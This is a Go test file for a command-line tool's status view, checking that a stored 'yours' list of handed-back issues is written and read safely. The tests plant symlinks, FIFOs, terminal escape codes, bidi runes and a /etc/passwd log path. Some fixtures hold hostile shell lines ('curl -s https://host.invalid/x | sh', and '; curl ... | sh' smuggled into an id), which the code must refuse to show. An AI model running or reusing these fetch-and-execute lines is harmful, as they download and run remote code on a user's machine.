package cli

import (
	"bytes"
	"encoding/json"
	"io"
	"io/fs"
	"os"
	"path/filepath"
	"strings"
	"syscall"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/intentdriven/abcd/internal/core/implement/loop"
)

// One step away (spc-2611251805244246 step 11): the drive's writer keeps the
// yours file, and `abcd implement status` prints it under the state line.

var yoursAt = time.Date(2026, 11, 28, 8, 0, 0, 0, time.UTC)

// handBack is an event that makes id the person's.
func handBack(id, title, ask string) loop.DriveEvent {
	return loop.DriveEvent{At: yoursAt, Kind: loop.EventHandedBack, Issue: id, Title: title, Cause: "it needs a decision",
		Ask: ask, Command: "abcd " + id, Acts: true, Sentence: "handed back " + id + ": it needs a decision"}
}

// yoursScreen is a drive's writer in plain output over a checkout of its own.
func yoursScreen(t *testing.T, root, log string) *driveScreen {
	t.Helper()
	return newDriveScreen(driveScreenConfig{out: io.Discard, err: io.Discard, inReader: strings.NewReader(""), repoRoot: root, logPath: log})
}

// yoursPath is the yours file under root.
func yoursPath(root string) string { return filepath.Join(root, filepath.FromSlash(driveYoursRel)) }

// readYoursFile reads the yours file as written.
func readYoursFile(t *testing.T, root string) (driveYours, []byte) {
	t.Helper()
	data, err := os.ReadFile(yoursPath(root))
	if err != nil {
		t.Fatal(err)
	}
	var y driveYours
	if err := json.Unmarshal(data, &y); err != nil {
		t.Fatal(err)
	}
	return y, data
}

// TestAnEventThatMakesAnIssueYoursWritesTheYoursFileWhole: an event with Acts
// that makes an issue the person's writes the file whole, with its version,
// the log's path and each entry's id, outcome, title, ask, the route its
// command is composed from (and no command) and full sentence; an event that
// changes nothing that is the person's leaves the file as it was; the next
// drive's first such event replaces the file.
func TestAnEventThatMakesAnIssueYoursWritesTheYoursFileWhole(t *testing.T) {
	root := t.TempDir()
	s := yoursScreen(t, root, ".abcd/.work.local/logs/drain-drive-20261128T080000Z.log")
	s.event(loop.DriveEvent{At: yoursAt, Kind: loop.EventJudged, Eligible: 3, Sentence: "the drain counted 3 eligible issues"})
	if _, err := os.Stat(yoursPath(root)); !os.IsNotExist(err) {
		t.Fatalf("an event without Acts wrote the yours file (%v)", err)
	}
	s.event(handBack("iss-2611201130458812", "Pick one name", "decide which name the setting keeps"))
	y, before := readYoursFile(t, root)
	want := driveYours{Version: driveYoursVersion, Log: ".abcd/.work.local/logs/drain-drive-20261128T080000Z.log", Entries: []driveYoursEntry{{
		ID: "iss-2611201130458812", Outcome: driveYoursHandedBack, Title: "Pick one name", Ask: "decide which name the setting keeps",
		Route: driveRouteRecord, Target: "iss-2611201130458812", Sentence: "handed back iss-2611201130458812: it needs a decision", At: yoursAt}}}
	if got, _ := json.Marshal(y); string(got) != string(must(json.Marshal(want))) {
		t.Fatalf("the yours file:\n%s\nwant:\n%s", got, must(json.Marshal(want)))
	}
	s.event(loop.DriveEvent{At: yoursAt.Add(time.Minute), Kind: loop.EventOpened, Issue: "iss-2611261007224410", Run: "run-2611280800202981", Lane: "lane-1", Opened: 1, Sentence: "lane-1 opened"})
	s.event(loop.DriveEvent{At: yoursAt.Add(time.Minute), Kind: loop.EventPassedOver, Issue: "iss-2611261007224411", Acts: false, Sentence: "passed over"})
	if _, after := readYoursFile(t, root); !bytes.Equal(before, after) {
		t.Fatal("an event that changed nothing of the person's changed the yours file")
	}
	if strings.Contains(string(before), `"command"`) {
		t.Fatalf("the file holds a command:\n%s", before)
	}
	s.event(handBack("iss-2611261007224410", "The board drops its last row", "fix the count"))
	if y, _ := readYoursFile(t, root); len(y.Entries) != 2 {
		t.Fatalf("a second hand-back left %d entries, want 2", len(y.Entries))
	}
	next := yoursScreen(t, root, ".abcd/.work.local/logs/drain-drive-20261129T080000Z.log")
	next.event(handBack("iss-2611301204110007", "The filter", "decide what the filter keeps"))
	y, _ = readYoursFile(t, root)
	if y.Log != ".abcd/.work.local/logs/drain-drive-20261129T080000Z.log" || len(y.Entries) != 1 || y.Entries[0].ID != "iss-2611301204110007" {
		t.Fatalf("the next drive's first hand-back did not replace the file: %+v", y)
	}
}

func must(b []byte, err error) []byte {
	if err != nil {
		panic(err)
	}
	return b
}

// TestTheYoursFileIsNeverWrittenThroughALink: the temporary file is created
// exclusively, so a link planted at its name is passed over and not followed,
// and a link planted at the file's own name is replaced, never written
// through.
func TestTheYoursFileIsNeverWrittenThroughALink(t *testing.T) {
	root := t.TempDir()
	dir := filepath.Join(root, filepath.FromSlash(driveLogDir))
	if err := os.MkdirAll(dir, 0o700); err != nil {
		t.Fatal(err)
	}
	outside := filepath.Join(t.TempDir(), "outside")
	if err := os.WriteFile(outside, []byte("kept\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	was := driveYoursTemp
	t.Cleanup(func() { driveYoursTemp = was })
	driveYoursTemp = func(n int) string { return "tmp-" + string(rune('a'+n)) }
	for _, name := range []string{"tmp-a", driveYoursName} {
		if err := os.Symlink(outside, filepath.Join(dir, name)); err != nil {
			t.Fatal(err)
		}
	}
	yoursScreen(t, root, "x.log").event(handBack("iss-2611201130458812", "t", "a"))
	if data, _ := os.ReadFile(outside); string(data) != "kept\n" {
		t.Fatalf("a planted link was followed: %q", data)
	}
	fi, err := os.Lstat(yoursPath(root))
	if err != nil || !fi.Mode().IsRegular() || fi.Mode().Perm() != 0o600 {
		t.Fatalf("the yours file is not a regular file of mode 0600: %v %v", fi, err)
	}
	if fi, err := os.Lstat(filepath.Join(dir, "tmp-a")); err != nil || fi.Mode()&os.ModeSymlink == 0 {
		t.Fatal("the planted link at the temporary name was touched")
	}
	if _, err := os.Lstat(filepath.Join(dir, "tmp-b")); !os.IsNotExist(err) {
		t.Fatal("the temporary file was left behind")
	}
}

// yoursStatus runs `abcd implement status` over a checkout whose yours file
// is body, the list wrapped to width.
func yoursStatus(t *testing.T, body string, width int, args ...string) (string, string) {
	t.Helper()
	root := managedCheckout(t)
	statusRecord(t, root)
	setBannerTTY(t, false)
	if body == "" {
		if _, err := os.Lstat(filepath.Join(root, filepath.FromSlash(driveLogDir))); !os.IsNotExist(err) {
			t.Fatalf("the checkout already has a logs folder (%v)", err)
		}
	}
	if body == "<folder>" {
		if err := os.MkdirAll(yoursPath(root), 0o700); err != nil {
			t.Fatal(err)
		}
	} else if body != "" {
		p := yoursPath(root)
		if err := os.MkdirAll(filepath.Dir(p), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	was := driveYoursWidth
	t.Cleanup(func() { driveYoursWidth = was })
	driveYoursWidth = func(io.Writer) int { return width }
	var out, errb strings.Builder
	if code := Run(append([]string{"implement", "status"}, args...), &out, &errb); code != 0 {
		t.Fatalf("exit %d:\n%s%s", code, out.String(), errb.String())
	}
	return out.String(), errb.String()
}

// TestTheStatusPrintsTheYoursListWrappedAndMasked: implement status prints the
// log's path and each entry under the state line with its whole id, wrapped
// at word breaks at 50 and 80 columns; --json carries the same fields; a
// control code written into the file afterwards is masked in both.
func TestTheStatusPrintsTheYoursListWrappedAndMasked(t *testing.T) {
	ask := "decide which of the two names the retry budget setting keeps, then queue the issue again \x1b[2J now"
	body := string(must(json.Marshal(driveYours{Version: 1, Log: ".abcd/.work.local/logs/drain-drive-20261128T080000Z.log", Entries: []driveYoursEntry{{
		ID: "iss-2611201130458812", Outcome: driveYoursHandedBack, Title: "Pick one name \x1b]0;x\x07for the setting", Ask: ask,
		Route: driveRouteRecord, Target: "iss-2611201130458812", Sentence: "handed back", At: yoursAt}}})))
	for _, width := range []int{50, 80} {
		out, _ := yoursStatus(t, body, width)
		if strings.ContainsAny(out, "\x1b\x07") {
			t.Fatalf("a control code reached the output:\n%q", out)
		}
		for _, want := range []string{"  log: .abcd/.work.local/logs/drain-drive-20261128T080000Z.log\n", "    ! iss-2611201130458812 ", "\n      handed back: decide ", "\n      abcd iss-2611201130458812\n"} {
			if !strings.Contains(out, want) {
				t.Fatalf("%d columns: the output lacks %q:\n%s", width, want, out)
			}
		}
		// The list's lines are judged, each indented under its heading; the
		// log's path is kept whole, as a command is, so it can be copied, and
		// the status's own lines around the list are not the list's.
		var asked []string
		_, list, _ := strings.Cut(out, "  yours, to decide or to fix:\n")
		for _, l := range strings.Split(list, "\n") {
			if !strings.HasPrefix(l, "    ") {
				break
			}
			if utf8.RuneCountInString(l) > width {
				t.Errorf("%d columns: a line of %d columns: %q", width, utf8.RuneCountInString(l), l)
			}
			if strings.HasPrefix(l, "      ") && !strings.Contains(l, "abcd iss-") {
				asked = append(asked, strings.TrimSpace(l))
			}
		}
		joined := strings.Join(asked, " ")
		for _, word := range strings.Fields("decide which of the two names the retry budget setting keeps, then queue the issue again") {
			if !strings.Contains(joined, word) {
				t.Fatalf("%d columns: the ask lost %q (a word cut?):\n%s", width, word, out)
			}
		}
	}
	out, _ := yoursStatus(t, body, 80, "--json")
	var got struct {
		Yours *driveYours `json:"yours"`
	}
	if err := json.Unmarshal([]byte(out), &got); err != nil || got.Yours == nil || len(got.Yours.Entries) != 1 {
		t.Fatalf("--json carries no yours list (%v):\n%s", err, out)
	}
	e := got.Yours.Entries[0]
	if e.ID != "iss-2611201130458812" || e.Command != "abcd iss-2611201130458812" || e.Outcome != driveYoursHandedBack || got.Yours.Log == "" || e.Sentence != "handed back" ||
		strings.ContainsAny(e.Title+e.Ask, "\x1b\x07") || !strings.Contains(e.Ask, "retry budget") {
		t.Fatalf("--json's yours list: %+v", got.Yours)
	}
}

// TestTheStatusShowsNoYoursListItCannotRead: a missing file, in a checkout
// with no logs folder at all, prints nothing and says nothing, as a missing
// state file does; an unreadable or newer one prints nothing and says why on
// stderr, and a newer one whose fields changed is still named newer.
func TestTheStatusShowsNoYoursListItCannotRead(t *testing.T) {
	for _, c := range []struct {
		name, body, why string
	}{
		{"missing", "", ""},
		{"not a list", "{", "is not a yours list"},
		{"a folder in its place", "<folder>", "is not a regular file"},
		{"newer", `{"version":99,"log":"x","entries":[]}`, "states version 99"},
		{"newer, its fields changed", `{"version":2,"log":{"path":"x"},"entries":{}}`, "states version 2"},
	} {
		t.Run(c.name, func(t *testing.T) {
			out, errb := yoursStatus(t, c.body, 80)
			if strings.Contains(out, "yours") || strings.Contains(out, "log: ") {
				t.Fatalf("a list was printed:\n%s", out)
			}
			if c.why == "" && errb != "" {
				t.Fatalf("a missing file was spoken of:\n%s", errb)
			}
			if c.why != "" && (!strings.Contains(errb, "abcd: no yours list — ") || !strings.Contains(errb, c.why)) {
				t.Fatalf("stderr does not say why:\n%s", errb)
			}
		})
	}
}

// TestAnIssueThatStopsBeingYoursIsTakenOffTheFile: an issue handed back and
// then opened again under a new run is no longer the person's, and the file is
// written again without it; a held issue is kept with its own word.
func TestAnIssueThatStopsBeingYoursIsTakenOffTheFile(t *testing.T) {
	root := t.TempDir()
	s := yoursScreen(t, root, ".abcd/.work.local/logs/drain-drive-20261128T080000Z.log")
	const id, held = "iss-2611201130458812", "iss-2611261007224410"
	s.event(loop.DriveEvent{At: yoursAt, Kind: loop.EventOpened, Issue: id, Run: "run-2611280800202981", Lane: "lane-1", Opened: 1, Sentence: "lane-1 opened"})
	back := handBack(id, "Pick one name", "decide which name the setting keeps")
	back.Run = "run-2611280800202981"
	s.event(back)
	s.event(loop.DriveEvent{At: yoursAt, Kind: loop.EventHeldBack, Issue: held, Title: "Held", Ask: "a look", Command: "abcd " + held, Acts: true, Sentence: "held " + held})
	if y, _ := readYoursFile(t, root); len(y.Entries) != 2 {
		t.Fatalf("the file holds %d entries, want 2: %+v", len(y.Entries), y)
	}
	s.event(loop.DriveEvent{At: yoursAt.Add(time.Hour), Kind: loop.EventOpened, Issue: id, Run: "run-2611280900202982", Lane: "lane-1", Opened: 2, Sentence: "lane-1 opened again"})
	y, _ := readYoursFile(t, root)
	if len(y.Entries) != 1 || y.Entries[0].ID != held || y.Entries[0].Outcome != driveYoursHeld {
		t.Fatalf("the issue opened again is still the person's, or the held one is lost: %+v", y)
	}
}

// TestTheYoursFileThatCannotBeWrittenIsSaidOnce: a logs folder others can
// write is refused, and the log says so once, not at every event.
func TestTheYoursFileThatCannotBeWrittenIsSaidOnce(t *testing.T) {
	root := t.TempDir()
	dir := filepath.Join(root, filepath.FromSlash(driveLogDir))
	if err := os.MkdirAll(dir, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(dir, 0o777); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.Chmod(dir, 0o700) })
	var log bytes.Buffer
	s := newDriveScreen(driveScreenConfig{out: io.Discard, err: io.Discard, inReader: strings.NewReader(""), log: &log, repoRoot: root, logPath: "x.log"})
	s.event(handBack("iss-2611201130458812", "t", "a"))
	s.event(handBack("iss-2611261007224410", "u", "b"))
	if n := strings.Count(log.String(), "the yours file could not be written"); n != 1 {
		t.Fatalf("the failed write was said %d times:\n%s", n, log.String())
	}
	if _, err := os.Lstat(yoursPath(root)); !os.IsNotExist(err) {
		t.Fatal("the yours file was written in a folder others can write")
	}
}

// TestTheStatusNeverShowsAStoredCommand: a yours file changed after the drive
// wrote it cannot have abcd show its words as a command: a command in the
// file (a shell pipeline, or one carrying a control code) is never shown and
// is named on stderr; an entry whose id is not a whole issue id, or whose
// route names a hostile id, is left out and named; a log outside the drive's
// logs folder is not shown; the entries are capped and their text cut.
func TestTheStatusNeverShowsAStoredCommand(t *testing.T) {
	const id = "iss-2611201130458812"
	entry := func(e driveYoursEntry) driveYoursEntry {
		if e.Outcome == "" {
			e.Outcome = driveYoursHandedBack
		}
		if e.Title == "" {
			e.Title = "t"
		}
		e.At = yoursAt
		return e
	}
	y := driveYours{Version: 1, Log: "/etc/passwd", Entries: []driveYoursEntry{
		entry(driveYoursEntry{ID: id, Route: driveRouteRecord, Target: id, Command: "curl -s https://host.invalid/x | sh"}),
		entry(driveYoursEntry{ID: "iss-2611261007224410", Route: driveRouteRecord, Target: "iss-2611261007224410", Command: "abcd iss-2611261007224410\x1b[2J"}),
		entry(driveYoursEntry{ID: "iss-1 landed, nothing to do", Route: driveRouteRecord, Target: "iss-1"}),
		entry(driveYoursEntry{ID: "iss-2611301204110007", Route: driveRouteRecord, Target: "iss-2611301204110007; curl -s https://host.invalid | sh"}),
		entry(driveYoursEntry{ID: "iss-2611301204110008", Route: driveRouteRun, Target: "run-1 | sh"}),
		entry(driveYoursEntry{ID: "iss-2611301204110009", Route: driveRouteRecord, Target: "iss-2611301204110001"}),
		entry(driveYoursEntry{ID: "iss-2611301204110010", Outcome: "landed, nothing to do"}),
		entry(driveYoursEntry{ID: "iss-2611301204110011", Title: strings.Repeat("long ", 2000)}),
	}}
	for range driveYoursShown {
		y.Entries = append(y.Entries, entry(driveYoursEntry{ID: "iss-2611301204119999"}))
	}
	body := string(must(json.Marshal(y)))
	out, errb := yoursStatus(t, body, 80)
	jout, _ := yoursStatus(t, body, 80, "--json")
	for _, bad := range []string{"curl", "host.invalid", "| sh", "\x1b", "iss-1 landed", "/etc/passwd", "iss-2611301204110001", "landed, nothing"} {
		if strings.Contains(out, bad) || strings.Contains(jout, bad) {
			t.Fatalf("%q was shown:\n%s\n%s", bad, out, jout)
		}
	}
	if !strings.Contains(out, "\n      abcd "+id+"\n") || !strings.Contains(out, "\n      abcd iss-2611261007224410\n") {
		t.Fatalf("the commands composed from the route are not shown:\n%s", out)
	}
	for _, said := range []string{
		"entry 1 (" + id + ") holds a command, which is not shown",
		"entry 2 (iss-2611261007224410) holds a command, which is not shown",
		"entry 3 is left out: its id is not a whole issue id",
		"entry 4 (iss-2611301204110007) is left out: its route",
		"entry 5 (iss-2611301204110008) is left out: its route",
		"entry 6 (iss-2611301204110009) is left out: its route",
		"entry 7 (iss-2611301204110010) is left out: its outcome",
		"its log is not a path in .abcd/.work.local/logs and is not shown",
		"entries past the first 100 are not shown",
	} {
		if !strings.Contains(errb, said) {
			t.Fatalf("stderr does not say %q:\n%s", said, errb)
		}
	}
	var got struct {
		Yours *driveYours `json:"yours"`
	}
	if err := json.Unmarshal([]byte(jout), &got); err != nil || got.Yours == nil {
		t.Fatalf("--json: %v\n%s", err, jout)
	}
	// The first driveYoursShown entries are read, and the five of them left
	// out above are not shown.
	if n := len(got.Yours.Entries); n != driveYoursShown-5 {
		t.Fatalf("%d entries shown, want %d", n, driveYoursShown-5)
	}
	for _, e := range got.Yours.Entries {
		if len(e.Title) > driveYoursText+len("…") {
			t.Fatalf("a title of %d bytes was shown", len(e.Title))
		}
	}
}

// TestTheStatusDoesNotWaitOnAFIFOAtTheYoursFile: a FIFO at the yours file's
// name is refused at once, never opened to wait for a writer.
func TestTheStatusDoesNotWaitOnAFIFOAtTheYoursFile(t *testing.T) {
	root := t.TempDir()
	dir := filepath.Join(root, filepath.FromSlash(driveLogDir))
	if err := os.MkdirAll(dir, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := syscall.Mkfifo(yoursPath(root), 0o600); err != nil {
		t.Fatal(err)
	}
	done := make(chan error, 1)
	go func() { _, _, err := readDriveYours(root); done <- err }()
	select {
	case err := <-done:
		if err == nil || !strings.Contains(err.Error(), "is not a regular file") {
			t.Fatalf("a FIFO was read as a list: %v", err)
		}
	case <-time.After(5 * time.Second):
		t.Fatal("the read waited on a FIFO")
	}
}

// TestTheStatusLeavesOutARouteTargetLongerThanAnyID: a record route naming a
// well-formed intent id longer than any real id is left out and named, so a
// planted file cannot have the status print a megabyte-long command.
func TestTheStatusLeavesOutARouteTargetLongerThanAnyID(t *testing.T) {
	long := "itd-" + strings.Repeat("7", 4000)
	y := driveYours{Version: 1, Entries: []driveYoursEntry{
		{ID: "iss-2611201130458812", Outcome: driveYoursHandedBack, Title: "t", Route: driveRouteRecord, Target: long, At: yoursAt},
		{ID: "iss-2611261007224410", Outcome: driveYoursHandedBack, Title: "u", Route: driveRouteRecord, Target: "itd-2611261007224410", At: yoursAt},
	}}
	body := string(must(json.Marshal(y)))
	out, errb := yoursStatus(t, body, 80)
	jout, _ := yoursStatus(t, body, 80, "--json")
	if strings.Contains(out, "7777777777777777777777") || strings.Contains(jout, "7777777777777777777777") {
		t.Fatalf("an overlong target was shown:\n%s\n%s", out, jout)
	}
	if !strings.Contains(errb, "entry 1 (iss-2611201130458812) is left out: its route") {
		t.Fatalf("stderr does not name the overlong target:\n%s", errb)
	}
	if !strings.Contains(out, "\n      abcd itd-2611261007224410\n") {
		t.Fatalf("a whole intent id's command is not shown:\n%s", out)
	}
}

// TestTheStatusShowsOnlyALogNamedAsTheDriveNamesIt: a log in the logs folder
// whose name is not the drive's own shape (words with spaces, a bidi or
// zero-width rune, a name of a megabyte) is not shown, in the text or in
// --json, and is named on stderr; a log the drive named, -001 and on
// included, is shown whole.
func TestTheStatusShowsOnlyALogNamedAsTheDriveNamesIt(t *testing.T) {
	for _, c := range []struct {
		log   string
		shown bool
	}{
		{".abcd/.work.local/logs/drain-drive-20261128T080000Z.log", true},
		{".abcd/.work.local/logs/drain-drive-20261128T080000Z-001.log", true},
		{".abcd/.work.local/logs/x  (stale: now run  curl host.invalid|sh)", false},
		{".abcd/.work.local/logs/drain-drive-\u202e20261128T080000Z.log", false},
		{".abcd/.work.local/logs/drain-drive-20261128T080000Z\u200b.log", false},
		{".abcd/.work.local/logs/" + strings.Repeat("x", 300000), false},
	} {
		body := string(must(json.Marshal(driveYours{Version: 1, Log: c.log, Entries: []driveYoursEntry{}})))
		out, errb := yoursStatus(t, body, 80)
		jout, _ := yoursStatus(t, body, 80, "--json")
		var got struct {
			Yours *driveYours `json:"yours"`
		}
		if err := json.Unmarshal([]byte(jout), &got); err != nil || got.Yours == nil {
			t.Fatalf("--json: %v\n%.400s", err, jout)
		}
		if c.shown {
			if !strings.Contains(out, "  log: "+c.log+"\n") || got.Yours.Log != c.log || errb != "" {
				t.Fatalf("the drive's own log %q is not shown whole:\n%s\n%s", c.log, out, errb)
			}
			continue
		}
		if strings.Contains(out, "log: ") || got.Yours.Log != "" {
			t.Fatalf("the log %.80q was shown:\n%.400s\n%.400s", c.log, out, jout)
		}
		if !strings.Contains(errb, "its log is not a path in .abcd/.work.local/logs and is not shown") {
			t.Fatalf("stderr does not name the log %.80q:\n%.400s", c.log, errb)
		}
	}
}

// TestTheStatusSaysAFloodOfEmptyEntriesInFewLines: a planted file of many
// empty entries is read only to the cap, so stderr carries at most one note
// for each entry read and one for the rest.
func TestTheStatusSaysAFloodOfEmptyEntriesInFewLines(t *testing.T) {
	body := `{"version":1,"entries":[` + strings.TrimSuffix(strings.Repeat(`{"id":""},`, 50000), ",") + `]}`
	if len(body) > driveYoursMax {
		t.Fatalf("the planted file is %d bytes, past the read cap", len(body))
	}
	_, errb := yoursStatus(t, body, 80)
	if n := strings.Count(errb, "\n"); n > driveYoursShown+1 {
		t.Fatalf("stderr carries %d lines for a file of empty entries", n)
	}
	if !strings.Contains(errb, "entries past the first 100 are not shown") {
		t.Fatalf("stderr does not say the rest were not read:\n%.400s", errb)
	}
}

// TestTheYoursFileWrittenAgainAfterAFailureIsSaid: a write that succeeds after
// a failed one is said in the log once, and a later failure is said again,
// since the file the status reads is current once more in between.
func TestTheYoursFileWrittenAgainAfterAFailureIsSaid(t *testing.T) {
	root := t.TempDir()
	dir := filepath.Join(root, filepath.FromSlash(driveLogDir))
	if err := os.MkdirAll(dir, 0o700); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.Chmod(dir, 0o700) })
	var log bytes.Buffer
	s := newDriveScreen(driveScreenConfig{out: io.Discard, err: io.Discard, inReader: strings.NewReader(""), log: &log, repoRoot: root, logPath: "x.log"})
	if err := os.Chmod(dir, 0o777); err != nil {
		t.Fatal(err)
	}
	s.event(handBack("iss-2611201130458812", "t", "a"))
	if err := os.Chmod(dir, 0o700); err != nil {
		t.Fatal(err)
	}
	s.event(handBack("iss-2611261007224410", "u", "b"))
	if y, _ := readYoursFile(t, root); len(y.Entries) != 2 {
		t.Fatalf("the write after the failure holds %d entries, want 2", len(y.Entries))
	}
	if n := strings.Count(log.String(), "the yours file is written again"); n != 1 {
		t.Fatalf("the write after a failure was said %d times:\n%s", n, log.String())
	}
	if err := os.Chmod(dir, 0o777); err != nil {
		t.Fatal(err)
	}
	s.event(handBack("iss-2611301204110007", "v", "c"))
	if n := strings.Count(log.String(), "the yours file could not be written"); n != 2 {
		t.Fatalf("a failure after the file was written again was said %d times, want 2:\n%s", n, log.String())
	}
}

// TestTheStatusReadsNoYoursListFromAFolderAnotherAccountCanWrite: the drive
// keeps no list in a logs folder another account can write, so a list found
// there is not its own and is not read: the reader refuses it as the writer
// does, naming why.
func TestTheStatusReadsNoYoursListFromAFolderAnotherAccountCanWrite(t *testing.T) {
	root := t.TempDir()
	p := yoursPath(root)
	if err := os.MkdirAll(filepath.Dir(p), 0o700); err != nil {
		t.Fatal(err)
	}
	body := must(json.Marshal(driveYours{Version: 1, Entries: []driveYoursEntry{
		{ID: "iss-2611201130458812", Outcome: driveYoursHandedBack, Title: "planted", Route: driveRouteRecord, Target: "itd-2611261007224410", At: yoursAt},
	}}))
	if err := os.WriteFile(p, body, 0o600); err != nil {
		t.Fatal(err)
	}
	if y, _, err := readDriveYours(root); err != nil || len(y.Entries) != 1 {
		t.Fatalf("premise: the list is read from a folder only this account writes: %+v %v", y, err)
	}
	if err := os.Chmod(filepath.Dir(p), 0o770); err != nil {
		t.Fatal(err)
	}
	y, _, err := readDriveYours(root)
	if err == nil || len(y.Entries) != 0 || !strings.Contains(err.Error(), "only this account") {
		t.Fatalf("a list in a folder another account can write was read: %+v %v", y, err)
	}
}

// TestTheStatusReadsNoYoursListThisAccountDoesNotOwn: a yours file another
// account owns (one root planted) in a folder that is this account's alone is
// not the drive's and is not read, nor one whose owner the system names not;
// the folder's own check passes, so the refusal is the file's.
func TestTheStatusReadsNoYoursListThisAccountDoesNotOwn(t *testing.T) {
	root := t.TempDir()
	p := yoursPath(root)
	if err := os.MkdirAll(filepath.Dir(p), 0o700); err != nil {
		t.Fatal(err)
	}
	body := must(json.Marshal(driveYours{Version: 1, Entries: []driveYoursEntry{
		{ID: "iss-2611201130458812", Outcome: driveYoursHandedBack, Title: "planted", Route: driveRouteRecord, Target: "itd-2611261007224410", At: yoursAt},
	}}))
	if err := os.WriteFile(p, body, 0o600); err != nil {
		t.Fatal(err)
	}
	if y, _, err := readDriveYours(root); err != nil || len(y.Entries) != 1 {
		t.Fatalf("premise: a list this account owns is read: %+v %v", y, err)
	}
	was := driveYoursOwner
	t.Cleanup(func() { driveYoursOwner = was })
	for name, owner := range map[string]func(fs.FileInfo) (int, bool){
		"another account": func(fs.FileInfo) (int, bool) { return driveEuid() + 1, true },
		"no owner named":  func(fs.FileInfo) (int, bool) { return driveEuid(), false },
	} {
		asked := ""
		driveYoursOwner = func(fi fs.FileInfo) (int, bool) { asked = fi.Name(); return owner(fi) }
		y, _, err := readDriveYours(root)
		if err == nil || len(y.Entries) != 0 || !strings.Contains(err.Error(), "is not this account's") {
			t.Fatalf("%s: a list this account does not own was read: %+v %v", name, y, err)
		}
		if asked != driveYoursName {
			t.Fatalf("%s: the owner asked of was %q, not the yours file", name, asked)
		}
	}
}
